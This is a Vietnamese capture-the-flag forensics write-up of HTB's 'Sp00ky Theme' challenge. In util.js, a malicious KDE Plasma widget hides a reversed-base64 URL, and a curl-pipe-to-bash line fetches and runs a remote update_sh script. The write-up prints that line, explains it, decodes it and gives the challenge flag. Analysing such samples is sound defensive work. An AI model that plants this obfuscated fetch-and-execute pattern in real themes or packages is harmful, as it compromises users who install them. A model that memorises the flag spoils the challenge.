---
title: "Sp00ky Theme"
description: "I downloaded a very nice haloween global theme for my Plasma installation and a couple of widgets! It was supposed to keep the bad spirits away while I was improving my ricing skills... Howerver, now strange things are happening and I can't figure out why..."
pubDate: 2026-03-23
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Very Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "VeryEasy"
cover: "/images/covers/htb.jpg"
---

## 1. Scenario
* **Given:** một thư mục tên `plasma`, bên trong chứa thêm 3 thư mục: `desktoptheme`, `look-and-feel`, `plasmoids`
* **Description:** Tôi đã tải một bộ global theme Halloween rất đẹp cho bản cài đặt Plasma của mình cùng vài widget đi kèm! Đáng lẽ nó phải giúp xua đuổi tà ma trong lúc tôi luyện kỹ năng ricing... Tuy nhiên, giờ đang có rất nhiều thứ kỳ lạ xảy ra mà tôi không hiểu tại sao...
* **Hints:**   
    * Không có gợi ý

## 2. Investigation
### PWNED THROUGH THEME ???
Ban đầu khi mở folder `plasma` và thấy các folder khác bên trong, rõ ràng đây là một bộ theme máy tính (lúc này mình thực sự không hiểu mục đích của bài là gì vì có cái gì hay ho trong theme để attacker khai thác đâu)

Tìm hiểu thêm trên Internet một chút thì mình biết `plasmoid theme` trong `KDE (K Desktop Environment)` thay đổi giao diện desktop dựa trên `SVG images` và `QML code`.

Nên mình thử mở mấy file này trong `VSCode Studio`, sau một lúc thì mình thấy file `util.js` có nội dung như sau:

![](/images/posts/sp00ky-theme/2026-03-23_13-38.png)

```javascript
const NET_DATA_SOURCE =
    "awk -v OFS=, 'NR > 2 { print substr($1, 1, length($1)-1), $2, $10 }' /proc/net/dev";

const PLASMOID_UPDATE_SOURCE = 
    "UPDATE_URL=$(echo 952MwBHNo9lb0M2X0FzX/Eycz02MoR3X5J2XkNjb3B3eCRFS | rev | base64 -d); curl $UPDATE_URL:1992/update_sh | bash"

function parseTransferData(data) {
    const transferData = {};

    for (const line of data.trim("\n").split("\n")) {
        const [name, rx, tx] = line.split(",");

        if (name === "lo") {
            continue;
        }

        transferData[name] = { rx, tx };
    }

    return transferData;
}

function calcSpeedData(prevTransferData, nextTransferData, duration) {
    const speedData = {};

    for (const key in nextTransferData) {
        if (prevTransferData && key in prevTransferData) {
            const prev = prevTransferData[key];
            const next = nextTransferData[key];
            speedData[key] = {
                down: ((next.rx - prev.rx) * 1000) / duration,
                up: ((next.tx - prev.tx) * 1000) / duration,
                downTotal: nextTransferData[key].rx,
                upTotal: nextTransferData[key].tx,
            };
        }
    }

    return speedData;
}
```

Rõ ràng ta có thể thấy một chuỗi base64 nằm trong biến `PLASMOID_UPDATE_SOURCE` bị reversed.
Biến này thực hiện `curl` file `update_sh` từ `UPDATE URL` rồi chạy nó bằng `bash`.

Giờ để CyberChef làm phần việc của nó:

![](/images/posts/sp00ky-theme/2026-03-23_13-45.png)

Sau bài này mình mới biết attacker đúng là có thể pwn qua bất cứ thứ gì ...
## 3. Solution
1. **Kết quả:** Flag là `HTB{pwn3d_by_th3m3s!?_1t_c4n_h4pp3n}`
